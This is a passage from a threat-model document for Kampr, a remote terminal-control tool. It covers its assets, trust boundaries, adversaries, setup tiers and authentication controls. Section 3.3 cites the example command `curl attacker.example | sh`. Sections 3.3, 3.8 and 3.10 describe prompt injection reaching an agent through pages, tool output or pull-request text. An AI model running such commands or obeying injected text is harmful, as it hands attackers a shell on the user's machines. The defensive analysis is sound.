# Threat model

**Kampr grants unrestricted code execution on every host it can reach.** It types into live
terminals as you, with your environment, with no command filtering. Anything that gets past its
authentication has a shell on your machine, and on every machine you have meshed to it.

That is the product, not a defect. It is also the only sentence in this document that matters if you
read no further: **do not expose Kampr to a network you do not control, and do not treat any rung of
the setup ladder as a substitute for the phone's own lock screen.**

This document is written to be checkable rather than reassuring. Where a control is weaker than it
looks, it says so. Where a risk is known and unfixed, it is listed under
[§7 Residual risks](#7-residual-risks-known-and-real) rather than omitted. The live defect list is
[`06-audit.md`](./06-audit.md); this file is the standing analysis, and the two are meant to be read
together.

Status: **released and unreviewed**. The security pass in `413083a` closed nine audited defects, each
with a test that failed first. It was not an external review, and one has not happened. Kampr is
published — see the releases — so the reachable surface is now whatever an operator has pointed at
the internet rather than whatever was on one desk.

---

## 1. Assets

In rough order of what an attacker actually wants:

| Asset | Where it lives | Why it matters |
| --- | --- | --- |
| **Command execution on the host** | Herdr's socket, reached through the node | The whole prize. Everything else is a route to this |
| **Everything on every terminal** | pane frames, scrollback, transcripts | Source code, credentials pasted into shells, API keys in agent output, `git` remotes, `ssh` sessions |
| **Agent transcripts** | `~/.claude/projects/**`, `~/.codex/sessions/**` | Whole-session history, often more complete than the terminal |
| **Device tokens** | SQLite (`kampr.db`, 0600) as SHA-256 digests; cleartext on the enrolled device | A token *is* the credential. There is no second factor at the bottom rung |
| **Passkey credentials** | SQLite, scoped to an RP ID | Not extractable; the risk is enrolment, not theft |
| **Pairing / mesh join codes** | SQLite as argon2id digests; **cleartext on a screen while in use** | A short-lived path to a full-role device |
| **The node's identity key** | `node.key`, 0600, in a 0700 config dir | It *is* the node's mesh credential; holding it is being that node |
| **The VAPID private key** | beside the database, 0600 in a 0700 dir | Signing pushes as this node to its subscribers |
| **The audit log** | `audit.jsonl`, 0600 | Reads back what was answered, what was run, and what was refused; also the only forensic record |
| **The CLI's own device token** | `client.toml`, 0600 in a 0700 config dir | A full-role token in the clear on the host, the same way an enrolled browser holds one |

---

## 2. Trust boundaries

```
   ┌─ the person holding the phone ─────────────────────────────────────────┐
   │   device token or passkey in a browser / app                           │
   └──────────────────┬─────────────────────────────────────────────────────┘
                      │  ①  network → node          TLS is the operator's job
   ┌──────────────────▼─────────────────────────────────────────────────────┐
   │  kampr node    binds loopback by default; --bind is an explicit act    │
   │    ②  token → device → role                                            │
   │    ③  role → operation      readonly is refused input/answer/manage    │
   └──────────────────┬─────────────────────────────────────────────────────┘
                      │  ④  node → herdr            NO BOUNDARY AT ALL
   ┌──────────────────▼─────────────────────────────────────────────────────┐
   │  herdr socket    filesystem-permission-scoped to your uid, and that    │
   │                  is the entire security model Herdr has                │
   └────────────────────────────────────────────────────────────────────────┘
```

A fifth boundary appears the moment a node joins a mesh: **hub → peer**, authenticated by ed25519
node keys that are entirely separate from user credentials. It is covered in
[§3.6](#36-a-compromised-hub-or-a-node-impersonating-a-peer), and the short version is that a
compromised hub owns every peer.

Boundary ④ is the one to understand. **Herdr has no authentication.** Its socket is a filesystem
object owned by your uid, and anything that can open it can drive every pane. The node is on the
inside of that boundary and does not re-create it — a full-role Kampr device is, for every practical
purpose, a shell.

Boundary ① is not Kampr's. The node speaks plain HTTP unless you configure its own TLS or put a
proxy in front of it. At the bottom rung of the ladder there is no ① at all.

**A boundary Kampr changes on the host itself:** Herdr's socket is uid-scoped, so a process running
as a *different* user — an agent you deliberately confined under `sudo -u agent-review` — cannot open
it. A TCP port is not uid-scoped; every uid on the host shares the network namespace. So installing
Kampr puts a door into your herd that a confined uid can knock on. Unlike a header-authenticated
bridge, **knocking is not enough**: it needs a device token, and tokens live in a 0600 database
inside a 0700 directory. That is a real improvement over trusting "local means trusted", and it is
not the same as the uid boundary being intact. If that boundary is the containment you rely on, the
port must not be shared — its own network namespace, or a uid owner-match firewall rule
(`nftables meta skuid`). A plain port firewall rule does not stop a same-host peer.

---

## 3. Adversaries

### 3.1 Someone on the LAN

Reaches the node only if you opted into `--bind`. Sees plain HTTP at the bottom rung, so on an
untrusted network they see **every frame of every pane in cleartext** and can replay a token lifted
from the wire.

Defended by: needing a token at all; a 39.6-bit pairing code behind argon2id, a 10-minute TTL,
single use, a global 10-attempt burn and a per-peer rate limiter (burst 5, one per 20 s); an origin
allowlist derived from the bind address rather than from the request.

**Not defended:** confidentiality or integrity of the connection itself. That is what the middle rung
of the ladder buys, and it is why the unencrypted banner is persistent rather than dismissible.

### 3.2 Someone holding your unlocked phone

Gets everything the device has, immediately. There is **no PIN, no idle lock, no re-authentication**,
and a passkey enrolled on the device does not help — the browser session is already authenticated.

Defended by: nothing in Kampr. The boundary is the phone's own lock screen and your ability to
revoke the device from another one, which takes effect on the open socket within two seconds.

This is a deliberate omission rather than an oversight, and it should be revisited if Kampr grows a
real session of its own. Adding a client-side lock that a page reload dismisses would be worse than
having none, because it invites someone to skip a control that actually works.

### 3.3 A malicious agent, or attacker-controlled content in a pane

The most interesting adversary, because it needs no access at all. An agent fetches a web page, reads
a file, or runs a tool whose output an attacker wrote. That content lands in a pane, and the pane is
rendered on your phone.

Defended by:

- **Pane output is never HTML.** It is a cell grid drawn to a canvas. There is no innerHTML path and
  no markup interpretation anywhere in the terminal surface.
- **A strict CSP with one external origin.** `default-src 'self'`, `connect-src 'self'`,
  `frame-ancestors 'none'`, `base-uri 'none'`, `object-src 'none'`, `form-action 'none'`. Scripts
  get `'wasm-unsafe-eval'` — required by Skiko and strictly weaker than `'unsafe-eval'`. Styles are a
  **single hash** covering the one `<style>` element Compose injects into its shadow root; the node
  used to carry `'unsafe-inline'`, which permitted it, and a hash is the better trade at the most
  attacker-influenced surface in the product. Note the two cannot be combined — a browser ignores
  `'unsafe-inline'` once any hash is present. The one origin beyond the node is
  `https://fonts.gstatic.com`, in `connect-src` and `font-src` only: Compose fetches a Noto face
  from it for a glyph the bundled fonts lack. What it learns is that a Kampr page met a script or
  symbol it had no font for, and a font is all it can return; a script injected into the page gains
  no channel it can address to anyone else.
- **Link detection is conservative, and nothing auto-navigates.** An OSC 8 hyperlink is a
  harness-*declared* URI and is treated as such; a bare URL found in cell text is *detected*, which
  is not the same thing. Detection is a strict scheme match rather than "anything with a dot in it",
  it runs over logical (soft-wrap-joined) lines so a URL wrapped at the grid edge is not missed, and a
  hit is shown on a labelled strip with an explicit Open. **Nothing in a terminal navigates on
  touch**, and the strip opens only `http`, `https` and `mailto`: an OSC 8 link with any other
  scheme is offered for Copy and nothing else. This is why link handling looks over-cautious: it is
  over-cautious on purpose.
- **A conversation link opens on tap.** A markdown link in the conversation view opens on a single
  tap, but only for the same three schemes; one with no scheme is a path, which opens Kampr's own file
  viewer or scrolls to a heading and never leaves the app, and any other scheme keeps its styling and
  opens nothing. The same holds in a markdown file being read. The residual is phishing:
  link text the agent chose over a URL it chose, one tap from a browser.
- **The conversation view passes markdown through to the client renderer** rather than to a DOM.

**Not defended:** an agent that decides to run `curl attacker.example | sh` has already succeeded
without involving Kampr at all. Kampr's surface here is the rendering of what an agent produces, not
the agent's own judgement.

**Also not defended:** a pane can display anything, including a convincing imitation of Kampr's own
UI, a fake pairing code, or a fake permission prompt. The chrome is drawn outside the pane surface,
which helps, and there is no confirmation dialog that a pane could spoof into — but a user who trusts
what a terminal says is trusting the terminal.

### 3.4 A hostile web page in another tab

Tries to drive the node from a page on another origin, using the browser's ambient credentials.

Defended by:

- **A same-origin gate on `/ws` and on every non-GET request.** The allowlist is built from the
  configured origin and the bind address, never from the request's own `Host` — reflecting `Host`
  makes `Origin == Host` true for a DNS-rebinding attacker, which is the whole trick.
- **No credential this node accepts is ambient.** A token travels as a WebSocket subprotocol
  (`kampr.token.<token>`) or an `Authorization` header, and a cross-origin page can set neither
  without a preflight the node will fail. The one credential that travels in a URL, a
  [stream ticket](#stream-tickets), is not ambient either: a browser never attaches it by itself, it
  reads one file and nothing else, and it is minted only by an authenticated, same-origin `POST`. The node once also accepted a `kampr_session` cookie as a
  fallback for a cookie-based client that was never built; that path is **gone**, because a cookie is
  the one credential a browser attaches by itself and keeping it left every un-gated `GET` one
  deployment decision away from being a CSRF read.

**Weaker than it looks:** the gate exempts `GET`/`HEAD`/`OPTIONS` on every path except `/ws`, so
`GET /api/devices` — the whole device inventory — has no origin check of its own. That is only safe
because of the bullet above: a cross-origin page cannot attach a credential, so the request it can
issue is an unauthenticated one. **Reintroducing any ambient credential would have to gate those
`GET`s at the same time.** `POST /auth/webauthn/authenticate/start` is likewise unauthenticated and
un-gated; it is bounded by a 128-entry challenge cap and the auth limiter.

### 3.5 Another uid on the same host

Covered under [§2](#2-trust-boundaries). It can reach the TCP port, cannot open Herdr's socket, and
needs a token it should not have. State and config directories are 0700; the database, both SQLite
sidecars, the audit log and its rotated generation, the node identity key and the CLI's own
`client.toml` are all 0600 — the WAL explicitly, because it holds pairing digests long before they
are checkpointed into the main file.

**Native sessions** ([`docs/17`](./17-native-sessions.md)) add a second uid-scoped object beside
herdr's socket: the session root, `$XDG_RUNTIME_DIR/kampr/s`, and each keeper's `ctl.sock`, which
hands out a dup of the session's PTY master and resizes it on request. That is boundary ④ again, owned by Kampr this time,
and with no more authentication than herdr's: anything running as your uid can type into every
native session. Two checks keep another uid out of it:

- **The root and each session directory must be 0700 and owned by your uid, and no directory above
  them may be writable by anyone but your uid or root unless it is sticky** (`kampr-keep/src/dir.rs`
  `check_private`). The `/tmp/kampr-<uid>/s` fallback for a host with no `XDG_RUNTIME_DIR` (a Mac uses `~/.kampr`) is the
  reason: another uid could create `/tmp/kampr-<uid>` first, swap in a `ctl.sock` of its own, and
  receive every keystroke the node writes to the "master" it handed back. Spawning or listing under
  such a root is refused.
- **Both ends of `ctl.sock` check the peer's uid** (`SO_PEERCRED`, `getpeereid` on macOS): the
  keeper serves only your uid, and a client refuses a socket served by any other.

Session logs are on tmpfs in the same private directory and hold everything the program printed, as
herdr's scrollback does in memory. **They outlive the session on disk**: under `[history] keep = true`,
the default, an ended session's log is copied into the history directory (`<state dir>/history`,
0700) and kept until it is pruned, 3 days or 2 GiB by default ([docs/30](./30-history-and-filters.md)).
A token or key a program printed is therefore readable there after a reboot, by your uid and by
whoever can read the state directory. `keep = false` restores the old behaviour, deleting the log
with the session.
Only under `[native] resume_shells = true`, which is off by default, is what a session last showed (500
rows, 256 KiB) also kept in the state directory, 0600 in a 0700 directory, so it can be offered after one
([docs/25](./25-program-resume.md)). Closing, forgetting or dismissing it deletes it, and a node that
starts without the setting, or with `resume = "off"`, deletes whatever an earlier one kept.

**The environment a session starts with is on disk only until the child has it.** `spec.json` carries
the creator's environment to the keeper, which may be started by systemd with nothing else in
common with the shell that ran `kampr new`, so tokens exported there pass through it. The keeper
blanks it the moment the child is spawned, and nothing reads it after: a restarted or upgraded
keeper takes the child over and never spawns again. What a terminal, multiplexer or harness set to
name the session it was running (`CLAUDECODE`, `CLAUDE_CODE_SESSION_ID`, its messaging token,
`TMUX`, `HERDR_*`, …) is never copied at all (`kampr-keep/src/dir.rs` `SESSION_SCOPED`). The child's
own `/proc/<pid>/environ` is readable by your uid either way, as every process's is.

**Claude's hooks** ([docs/12 W11](./12-harness-briefs.md)) add a third: `hooks.sock` in the same
private runtime directory (`$XDG_RUNTIME_DIR/kampr`, 0700, ancestors checked by the same
`check_private`; overridable in config), which `kampr hook` writes each Claude Code hook event to.
The node checks the peer's uid with `SO_PEERCRED` (`getpeereid`-backed on macOS) and drops any
other, and routes an event only to a pane whose process tree holds the peer's pid; an event from a
process no pane hosts is answered with nothing. **A reply on this socket approves tool use with the
same authority as an `answer` keystroke** — `allow`, `allow` with the request's own
`updatedPermissions` (which can change the session's mode or add rules), or `deny` — and is only
ever sent for an `answer` or `answer.submit` from a device that may write, audited as one; a press
that names a question no longer standing (`id`) decides nothing. Anything
running as your uid can already connect and impersonate a Claude, but it gains nothing it could
not do by typing into the pane. Installing the hooks writes the operator's own Claude settings
(`~/.claude/settings.json`, or a project's `settings.local.json`) with a command naming this node's
executable and socket; it is a write-gated, audited `manage` op, and the command is
`[ -x <exe> ] && <exe> hook … 2>/dev/null; exit 0` so a removed or older Kampr is silent and never
returns the exit 2 Claude reads as a decision (#630). A node whose state
directory is not the default names its socket `hooks-<hash>.sock` (a node starting removes those an hour old that
nobody answers on), so a test node or a second node
of the same uid never takes the socket the operator's sessions are pointed at.

**Not chmod'ed:** `config.toml`, which relies on its 0700 parent. It holds no secrets today (node id,
bind, origin, `trust_proxy`, paths to TLS material) and it would be better with an explicit mode.

### 3.6 A compromised hub, or a node impersonating a peer

Once a mesh link exists, **the hub is a client of every peer** — it sends `watch`, `input` and
`manage` over the ordinary v1 protocol, backwards. So a compromised hub has a shell on every peer,
and there is no per-peer scoping that would stop it. This is the centralisation the shape buys the
NAT traversal with, and it is chosen knowingly.

Defended by: node identity being an ed25519 keypair generated on first run, with the **public key as
the credential and the primary key** — a node that regenerates its identity is a different node and
must be enrolled again. Authentication is mutual and transcript-bound, so the peer refuses an
impostor answering at the hub's URL just as the hub refuses an impostor dialling in. Joining uses a
single-use, time-boxed, argon2id-digested invite with the same attempt-burning rule as a device
pairing code, and the key is pinned at first connection while the operator is looking at the
fingerprint.

**Mesh auth is a separate credential system from user auth**, so a compromised viewer session cannot
impersonate a node and a revoked device has no bearing on a link. That separation is the single most
important property here.

**One enrolled peer may not impersonate another.** A herd on a shared hub is several machines that
trust the hub and not each other, so the boundary that matters most here is the one between two
peers. The handshake authenticates a *key*; the node id it dials in with is its own word about
itself, as is everything it says afterwards, and its `herd` message can name any node it likes.
Four checks hold the boundary, and all four are on the hub:

- **A node id belongs to the key that enrolled with it.** The enrolment row records what the
  connection that spent the join code claimed; an ordinary reconnect writes nothing back to it, and
  a `hello` whose `node_id` differs from that row — or collides with another enrolled node, or with
  the hub's own — is refused `wrong_node` and audited as `mesh.refused`, so the attempt is on the
  record rather than in a log line. This is the check the other three cannot substitute for,
  because the one moment worth taking an id is while the machine that owns it is **down**: nothing
  live holds it then, and a hub that believed the latest claim would hand the id over and refuse the
  owner every reconnect afterwards, behind a `warn!` nobody reads.
- A link whose authenticated node id is already held by a live link is **refused and closed**, so
  an enrolled machine cannot dial in as its neighbour and race for the traffic.
- An advertised node or pane whose id belongs to a *different* live link, or to the hub's own
  machine, is **dropped** as it arrives, and a link that authenticates as an id takes it back from
  anything that had merely claimed it. Connection order therefore decides nothing. The hub's own id
  is part of this check because nothing else covers it: the live links hold every id but that one,
  so a peer advertising it used to be merged in beside the real entry, where a client keyed on node
  id keeps whichever arrived last — the operator's own machine renamed, marked offline, or given
  panes it does not have, by a peer.
- A pane is routed by the **authenticated** node id first, and only then by what a peer advertised.

Without them, an enrolled-but-hostile machine could advertise a victim's node id and be handed that
victim's `watch`, `input` and `manage` traffic — one host reading and typing into another's
terminals, through the hub that exists to join them.

**A name is not a credential, and revocation does not treat one as one.** A peer chooses the name
it enrols under, so two rows can answer to `laptop`; `kampr mesh revoke` acts on a public key, a
fingerprint or a node id exactly, and on a *name* only while exactly one node answers to it —
otherwise it names the candidates and cuts nothing off. Revoking the wrong machine and reporting
success is the failure that shape avoids.

A revoked peer also loses the link it already holds: the hub re-reads the enrolment row on every
keepalive tick, because `kampr mesh revoke` runs in a different process and only writes SQLite.

**Not defended, and worth stating:** first-connection key pinning is trust-on-first-use. If the join
code is intercepted *and* the attacker answers at the URL before the operator's node does, the
fingerprint the operator is shown is the attacker's. Compare it out of band if the join crosses a
network you do not control.

**`--fingerprint` does not protect the join code.** It protects the *signature*: the pin is checked
against the hub's challenge before this node signs anything, so a stranger answering at the hub's
address collects no signature and the join fails loudly. But the code travels in `mesh.hello`, the
first message on the socket, before any challenge can arrive — so by the time the fingerprint is
compared, an impostor at that address is already holding a live single-use code. The message order
is deliberate (it is what makes the peer's pin check precede its own signature) and is not changing;
what covers the code is TLS. Join over `wss://`, and treat a `wrong_hub` refusal as a code to
re-mint and an incident to look at, not as a typo.

**A machine run over ssh trusts the node that runs it as it trusts the ssh login itself**, and no
further: the child's key is minted by the hub and is good only while the hub enrols it. Three things
are held in code. The target and the remote path are limited to characters neither ssh nor the far
side's shell reads as anything else, the target cannot start with `-` in either half, and `--` ends
ssh's options before it. The key is written to the command's stdin only after the command has greeted
as kampr, never to an argv or an environment. What the far side writes about why it failed is cut to
300 characters with control characters removed before it reaches a herd. The link runs in batch mode
with no agent forwarding, no other forwards and no shared connection, whatever `~/.ssh/config` says;
it may still log in with any agent the node's own environment names. Host key checking is left as the operator
configured it. `[[ssh]] program` names a program the node runs, so whoever can write `config.toml` can run one, as they could through `[herdr] binary`. A machine that was taken over
can say anything about its own panes, like any peer, and nothing about another node's. What it does
not defend: whoever holds the hub's ssh key has the same login without kampr.

Exercised on one machine, not across two hosts. `crates/kampr-node/tests/mesh.rs` drives real nodes
over a real socket into the hub's own `/mesh` endpoint — the handshake, the enrolment store on disk
and the serve loop are the shipped ones — and covers all four checks above in **both connection
orders**, both revocations (a second process writing SQLite, and a client of the hub spending a
device token), and a peer that stops answering keepalives. What no test here has is a network: NAT, real latency and loss, TLS
termination at a proxy, and clock skew between hosts remain designed-and-implemented rather than
exercised.

### 3.7 A read-only device

Its own category, because it is the adversary the arming mechanism exists for. A `readonly` device is
one you half-trust, and it **receives every server-to-client message**: every frame of every pane,
scrollback, and transcripts. It cannot type. Read-only bounds damage; it does not bound disclosure,
and it is not a sandbox.

That is what made a printed pairing code dangerous, and it is covered in
[§7.1](#71-the-pairing-arming-race).

A read-only device that reaches a hub reads every pane on **every peer**, not just the hub's own.
"Half-trusted" scales with the herd.

It can also list the herd's pull requests (docs/37): titles, repositories and people from every GitHub login on every
machine, private repositories included. An agent's grant can too. Neither is ever sent a token.

### 3.8 An agent device

`kampr mcp` (docs/28) runs as an `agent` device. It writes to terminals as a `full` one does, on
every peer of its hub, and it is refused the device inventory, pairing, passkeys and the mesh, so it
cannot mint, promote or revoke a device. It is also refused typing into a pane that is asking for a
password, in any mode.

**None of that contains an agent that is not cooperating.** It runs as the node's own Unix user, and
that user can mint a `full` device from the node's state directory (§5, "The CLI mints itself a
device") or read the hub profile's token from `client.toml`. A grant buys attribution, visibility in
the herd and a revoke from the phone. Containment takes a different Unix user or a different
machine. Output an agent reads can carry a prompt injection (§3.3), and a grant is a shell on every
node for whatever subverts it.

**A grant's mode is enforced on the hub** (docs/28 §"Policy"), the only node that knows which device
wrote. Approvals are answered only by a `full` device, over its own socket: an agent cannot answer
its own approval, and a read-only device cannot either. **A notification may answer one, and may answer
an agent's question** (docs/16). It used to only open the app, so that every yes came from an app a
person had in front of them. That bought little: the same device's token already answers over the
socket, and opening the app checks nothing. What was worth keeping is kept another way:

- **What is agreed to is on the notification.** The button exists only where the agent said what it
  asks through an API and the body holds all of it. A question read off a screen still opens the app.
- **Being told is a rule's to decide, and answering is not** (docs/38 §5). A rule that is off or too
  narrow leaves the agent waiting until it lapses, which is a refusal. Agents cannot write rules.
- **A press is for one question.** It carries the question's id, so a stale notification cannot
  approve the next request.
- **It is the device's own.** The press goes over HTTP with the device's token, only a `full` device
  may make it, and it is audited as that device's with `"notification": true`. An agent's grant is
  refused both routes and the `pane.answer` op a hub relays them by.
- **Nothing is allowed for good** by it, beyond what an `ask_new` grant's plain Allow already
  remembers.
- **Android wants the phone unlocked.** A browser gives a service worker no way to ask, so whoever
  can press a web notification on a locked phone can allow what it names. Use the Android app, or
  leave push off, where that matters.

### 3.9 A page served through a forwarded port

A forward (docs/31) serves a dev server on a machine's loopback or its own LAN address at `<port>-<machine>.<domain>`, a
subdomain of Kampr's own origin, and the page it serves is code Kampr does not vouch for.

- **It reaches nothing of Kampr's.** The hub routes a forward host before anything else, so a page
  there never reaches `/ws` or `/api` on that host. Its requests to `kampr.oldug.com` carry no
  credential, because Kampr has no ambient one (`same_origin` in `http.rs`). Writes from it fail
  the `Origin` check, as from any other origin.
- **It cannot borrow the operator's passkey.** A subdomain may ask the browser for an assertion
  against the RP ID `kampr.oldug.com`. webauthn-rs checks the origin exactly, and no subdomain is
  allowed, so the node refuses the assertion it gets back.
- **It never sees a Kampr credential.** The session cookie `kampr_fwd` is host-only and HttpOnly,
  and the hub strips it before the request goes down the link. Caddy has already stripped the gate
  cookie and header.
- **What it can do:** send same-site requests to every `*.oldug.com` service, which carry their
  `SameSite=Lax` cookies, and set cookies on the parent domain. Kampr is unaffected, because a tossed
  `kampr_gate` sits beside the real one without replacing it, but other services under the apex are
  exposed to it.

Opening a forward takes a device that may write. The ticket is single-use, lasts 60 s and is bound
to one host. The session it opens is a signed cookie, good for 24 h, renewed at 12 h and never past
7 days from the tap that opened it, so it outlives a hub restart. It carries the digest of the device token, never the token. Every proxied
request re-reads the device behind it, so a revoke or a demotion ends the forward on the next
request. The signing keys rotate daily in `<state dir>/forward-keys.json`, and deleting that file
ends every forward at once.

---

### 3.10 Somebody whose words set off an automation

A rule (docs/38) starts commands and types prompts on any machine in the herd with nobody watching, and what sets it off can be a stranger: anyone who can ask the operator for a review.

- Only a full device writes, runs or allows a rule. An agent's grant never covers it, in any mode, and neither does `pane.say`.
- What a stranger chose reaches a command as one argument, never through a shell, never as an option when it is the whole argument, and only from fields that cannot hold a sentence. A pull request's title is not one of them.
- An agent told to read a pull request still reads what a stranger wrote in it. **That is not defended**: such a rule should name its repositories or authors and run where little can be reached.
- Anything running as the kampr user can `kampr fire`, and so set off a rule that listens for it. It cannot write the rule.
- A rule runs at most so many times a day, does not set off another unless that one says so, and is written down before it starts.

## 4. What each rung of the ladder does and does not protect against

| | Bottom rung (`http://<ip>:<port>`) | Middle (`https://<hostname>`) | Public / Tailscale |
| --- | --- | --- | --- |
| Credential | pairing code → bearer token, **30-day expiry** | **passkey** — phishing-resistant; token expires after 30 days unused | same |
| Wire confidentiality | **none** | TLS | TLS |
| Token replay from the wire | **possible** | prevented | prevented |
| Phishing a credential | possible (a code is a code) | prevented (origin-bound) | prevented |
| Push, PWA install | unavailable (not a secure context) | available | available |
| Reachability | LAN only, and only if you asked | LAN only unless you publish DNS | **internet-reachable** |
| Stolen unlocked phone | not defended | not defended | not defended |
| Malicious pane content | same defences at every rung | | |

Two things this table is saying that are easy to miss.

A passkey in the Android *app* additionally needs Digital Asset Links, which needs a hostname
reachable from the public internet by Google's own fetcher — see [`10-passkeys.md`](./10-passkeys.md).
The browser has no such requirement, and a node with no passkey at all is a supported configuration
rather than a broken one.

**HTTPS on an IP address does not move you up a rung.** It buys a secure context — so service workers
may work — and still no passkeys, because a WebAuthn RP ID must be a registrable domain and the
working group [declined](https://github.com/w3c/webauthn/issues/1358) to allow IP addresses.
`localhost` is the single exception, which is why `http://localhost:8790` is a passkey origin and
`http://127.0.0.1:8790` is not.

**The top rung is not more secure than the middle one; it is more reachable.** Publishing DNS adds no
control and removes the "an attacker must already be on my network" precondition. The passkey stops
being a nicety and becomes the only thing between the internet and a shell. Take that rung
deliberately or not at all.

---

## 5. Controls, and what each one actually buys

**Loopback by default.** `--bind` is an explicit act that prints what it means: *"reachable from
every device on this network. Anything that pairs here can type into every terminal on this host."*
This shipped wrong once — bound to `0.0.0.0` in cleartext, reversing the project's own policy and
crossing its own gate — which is the reason it now has a test named after the roadmap item.

**Device-bound tokens.** 256 bits from the system CSPRNG, stored as a bare SHA-256 digest (there is
no preimage worth searching for at that entropy, so a KDF would be theatre). Resolution joins through
the device row, so revoking a device kills every token it holds without touching a token row.

**Every token expires.** On Tier 0 the term is a fixed 30 days, renewed only by hand
([§7.5](#75-renew-extends-a-token-in-place)). On a passkey tier it is 30 days that slide: a token in
use is pushed forward once less than half its term is left, so a phone in daily use never notices,
and a token lifted from a device nobody opens dies within a month. A passkey sign-in revokes the
device's other tokens, and `POST /auth/logout` revokes the one that called it, which is what the
client's sign-out does.

**A pairing code is a real credential and is treated as one.** Eight characters from a 31-symbol
confusable-free alphabet — 39.6 bits, which is guessable if you may guess often, so the limits are
the defence rather than decoration: argon2id at default cost (19 MiB, t=2) makes each attempt
expensive, the TTL is 10 minutes, redemption is single-use inside one transaction so two devices
racing a code cannot both win, a per-peer token bucket allows a burst of 5 then one per 20 s, and a
**global counter burns every outstanding code after 10 misses** — which survives IP rotation, unlike
the limiter.

**Revocation and demotion bite mid-session.** A session captured its device at handshake and never
looked again, so a revoked device kept writing until its socket happened to drop. It now re-reads the
device row every two seconds *and* on a broadcast *and* synchronously before every `input`, `answer`,
`manage` and `att.fetch` — the last because the file-id form of an attachment reads an arbitrary path
on the host, and the whole argument for serving one is that it is equivalent to typing, so it is
gated like typing rather than left open until the next recheck. Both mechanisms are needed: the
control an operator actually uses runs in a different process and only writes SQLite, so a broadcast
alone would not reach it. A revocation or an expiry
sends `error{revoked}` and closes.

**Roles are enforced at the verb, not at the connection.** A `readonly` device keeps its stream and is
refused `input`, `answer`, `notify` and `manage` with `not_writer`, and the same role gate refuses it
the device inventory, the pairing surface, the mesh surface and passkey registration over HTTP with a
403. **Every one of those refusals is now recorded** as a `refused` audit line naming the verb, the
pane, the device and how many times it has happened in this incident — a half-trusted device probing
what it can reach was the one thing this node did not write down. The line rate is bounded by
construction: an incident is logged on attempts 1, 2, 4, 8 … so a client retrying in a loop costs a
line per doubling rather than a line per attempt, and a quiet minute starts a fresh incident so an
occasional refusal is never the one that goes unrecorded. `prefs` is *allowed* for read-only, because
bounding the write is the right control rather than gating the role — a full device could fill a disk
just as easily. So prefs are bounded for everyone: the pane must exist, the blob is capped at 2 KiB,
and a device keeps at most 256 panes' preferences, least-recently-updated evicted first.

**The CLI mints itself a device, and that is not a bypass.** `kampr` with no subcommand opens this
machine's herd, and the credential it uses is a device it enrolled for itself: `cli@<hostname>`, full
role, listed by `kampr setup`, revoked like any other, and written to the audit log as
`device.minted` at creation. **There is no code path here that authenticates without a token.** What
the rung requires is *write* access to the node's own state database — and that is already a strictly
larger permission than the token it produces, because anything that can write `kampr.db` can insert a
device row and a token digest of its own choosing without going near this code. The database holds
token *digests* rather than tokens, so the argument is not "the tokens were readable anyway"; it is
that minting one needs exactly the access that forging one needs. The token itself is then held in
the clear in `client.toml`, 0600 inside the 0700 config directory, exactly as an enrolled browser
holds its own. **So the control that carries this is the 0700 state and config directory**
([§3.5](#35-another-uid-on-the-same-host)) and nothing in this path. It reuses one device across runs
rather than minting one per invocation, so the device list stays readable and a revocation is not
undone by the next command — a revoked one is not re-presented, it is replaced by a fresh enrolment
the operator can see, and the token carries the node's own Tier-0 term rather than never expiring —
a plaintext bearer credential on every machine that runs `kampr` is exactly the asset the 30-day term
exists to age out.

**Reviewed.** A security pass over this rung (2026-08-28) verified the claim above against the code
rather than the prose: `create_device` and `mint_token` are plain inserts into `devices` and
`tokens`, `Store::open` needs write access, and `mint_token` stores `secret::digest(token)` — so
read access yields digests and minting requires exactly the access forging requires. It also
confirmed no code path here authenticates without a token, that the device is identifiable
(`user_agent = "kampr-cli"`, named `cli@<hostname>`, listed by `kampr setup`), and that a revoked
device is replaced rather than re-presented. Two things it changed: the token had no expiry at all,
and the first draft of this section rested on a **false** premise — that state-directory *read*
access already yielded every token — which is now stated as the write-access argument it always
should have been.

**Rate limiting** is a token bucket keyed on the peer, with pairing at burst 5 / one per 20 s and
authentication at burst 20 / one per 2 s. Successful authentication forgets the bucket, or a device
that keeps working eventually locks out the only device that ever had a valid token.

**`X-Forwarded-For` reads the hop the proxy appended**, not the one the client sent. Reading the head
is what makes a rate limiter forgeable by the traffic it exists to limit. `trust_proxy` is opt-in and
never inferred, and it is a list of addresses rather than a switch: the header is believed only on a
connection from one of them, so a host on the LAN that reaches the node directly cannot forge it.
An IPv6 client is keyed on its /64, because one host picks addresses from that range at will.

**A connection that never finishes costs a bounded amount.** A request's headers get 10 s and a
TLS handshake the same, a body may go quiet for 30 s between frames, and past 1,024 open
connections the node stops accepting until one closes (`kampr-node/src/serving.rs`). The node
also refuses to start in cleartext on a public bind address unless `server.allow_cleartext` is set.

**The gate** (docs/15 §8) is a lock in Caddy, outside Kampr: every request without a 256-bit secret,
as the `X-Kampr-Gate` header or the `kampr_gate` cookie, is answered 404 before it reaches a Kampr
route. It takes the whole unauthenticated surface (§7.7) off the internet, and a stolen Kampr token
is useless without it. Caddy strips the secret before proxying, so the node never holds it, and a
Caddy started without the secret in its environment refuses the Caddyfile rather than gating on an
empty one. **What it does not buy:**
it is a bearer secret, so anything that terminates the TLS — a corporate inspecting proxy — sees it
along with everything else. It keeps out the internet, not the office.

**WebAuthn hygiene.** Challenges are 128-bit, single-use (removed on take, then re-checked for
expiry), 5-minute TTL, held in memory only, capped at 128 with oldest-first eviction, and
type-confusion between a registration and an authentication challenge is not possible. User
verification is required and counter regression is rejected by the library, which Kampr relies on
rather than re-implementing. Credentials are scoped to the RP ID **and** joined to a live device, so a
passkey registered against a hostname the node no longer answers on authenticates nobody.

<a id="stream-tickets"></a>**Stream tickets.** A media element (`<audio>`, `<video>`, Android's
`MediaPlayer`) fetches a URL and cannot carry an `Authorization` header, so `POST
/api/attachment/{locator}` mints a ticket and `GET /api/stream/{ticket}` serves that one attachment
with no header. A ticket is a **capability URL for one file**: 256 bits from the system CSPRNG,
standing for the minting device's token and one locator, and for nothing else. Minting applies the
attachment route's own gates (a read-only device is refused a path form with the same audited 403)
and passes the same-origin gate, so a page on another origin can neither mint one nor learn one. It
lives **12 hours** — a recording can be hours long and its player re-requests on every seek — and in
memory only, capped at 512 with the expired evicted first, then the oldest. The TTL is **not** what
revocation rests on: **every stream request authenticates the stored token again**, so revoking or
expiring the device stops a player on its next range request. `Referrer-Policy: no-referrer` is
already on every response, so a ticket never leaves in a `Referer`.

**Residual risk:** a ticket is in a URL, so it lands where URLs land — browser history, devtools,
the media player's own logs, a proxy's access log. Whoever holds a leaked one can read **that one
file**, for at most 12 hours from minting and only while the device that minted it is live. They
